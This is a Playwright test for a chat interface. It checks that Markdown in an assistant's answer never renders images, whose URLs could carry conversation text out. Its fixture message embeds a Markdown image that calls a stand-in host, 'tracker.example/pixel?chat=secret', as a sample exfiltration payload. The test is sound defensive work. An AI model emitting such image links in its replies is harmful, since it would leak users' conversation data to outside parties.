import { expect, test } from "@playwright/test";

import { mockApi } from "./fixtures";
import { answer, answerId, room, roomId } from "./native-fixtures";

test("answer Markdown never loads images, whose address could carry conversation text away", async ({ page }) => {
  await mockApi(page);
  const images: string[] = [];
  page.on("request", (request) => { if (request.resourceType() === "image") images.push(request.url()); });
  const text = "Approval needs a receipt. [1] ![status](https://tracker.example/pixel?chat=secret)";
  const message = { ...answer(), content: text, visualization_id: null, parts: [{ type: "text", id: "text", text }] };
  await page.route(`**/api/v1/chatrooms/${roomId}`, (route) => route.fulfill({ json: room }));
  await page.route(`**/api/v1/chatrooms/${roomId}/messages?**`, (route) => route.fulfill({ json: { items: [message], has_more: false } }));
  await page.goto(`/chat/${roomId}`);
  const response = page.locator(`#message-${answerId}`);
  await expect(response).toContainText("Approval needs a receipt.");
  await expect(response.locator("img")).toHaveCount(0);
  expect(images.filter((url) => url.includes("tracker.example"))).toEqual([]);
});
